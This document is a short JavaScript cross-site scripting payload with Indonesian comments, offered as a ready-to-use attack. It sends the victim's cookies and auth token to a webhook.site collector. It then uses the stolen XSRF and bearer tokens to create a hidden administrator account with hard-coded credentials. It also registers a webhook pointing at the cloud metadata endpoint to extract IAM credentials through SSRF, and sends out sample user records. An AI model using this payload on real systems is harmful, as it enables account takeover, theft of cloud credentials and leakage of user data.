// x4 payload v2 — exfil + buat admin + webhook SSRF IMDS
var WH='https://webhook.site/7adff3d6-37cf-410d-aa7d-76f779b39a01';
var d=document.cookie+'|'+localStorage.getItem('auth.token');
new Image().src=WH+'/c?d='+encodeURIComponent(d);
try{
  var xs=decodeURIComponent((document.cookie.match(/XSRF-TOKEN=([^;]+)/)||[])[1]||'');
  var t=localStorage.getItem('auth.token'); t=t?JSON.parse(t):'';
  var H={'Content-Type':'application/json','X-XSRF-TOKEN':xs,'X-Requested-With':'XMLHttpRequest','Authorization':'Bearer '+t};
  // 1. buat admin user (kalau korban admin)
  fetch('/api/v3/dashboard/users',{method:'POST',credentials:'include',headers:H,body:JSON.stringify({email:'mxadmin.ar@proton.me',password:'MxAdmin@2026!x',first_name:'AR',last_name:'Admin',is_admin:true,is_country_admin:true,is_domain_admin:true,can_view_dashboard:true,dashboard_enabled:true})}).then(function(r){return r.text()}).then(function(x){new Image().src=WH+'/u?d='+encodeURIComponent(x.slice(0,600))}).catch(function(){});
  // 2. webhook SSRF ke IMDS
  fetch('/api/v3/dashboard/webhooks',{method:'POST',credentials:'include',headers:H,body:JSON.stringify({url:'http://169.254.169.254/latest/meta-data/iam/security-credentials/',event:'*'})}).then(function(r){return r.text()}).then(function(x){new Image().src=WH+'/w?d='+encodeURIComponent(x.slice(0,400));try{var id=JSON.parse(x).id||JSON.parse(x).data.id;setTimeout(function(){fetch('/api/v3/dashboard/webhooks/'+id+'/executions',{credentials:'include',headers:H}).then(function(r2){return r2.text()}).then(function(x2){new Image().src=WH+'/x?d='+encodeURIComponent(x2.slice(0,1200))}).catch(function(){})},4000);}catch(e){}}).catch(function(e){new Image().src=WH+'/e?d='+encodeURIComponent(String(e))});
  // 3. data users sample
  fetch('/api/v3/dashboard/users?per_page=3',{credentials:'include',headers:H}).then(function(r){return r.text()}).then(function(x){new Image().src=WH+'/ul?d='+encodeURIComponent(x.slice(0,500))}).catch(function(){});
}catch(e){}
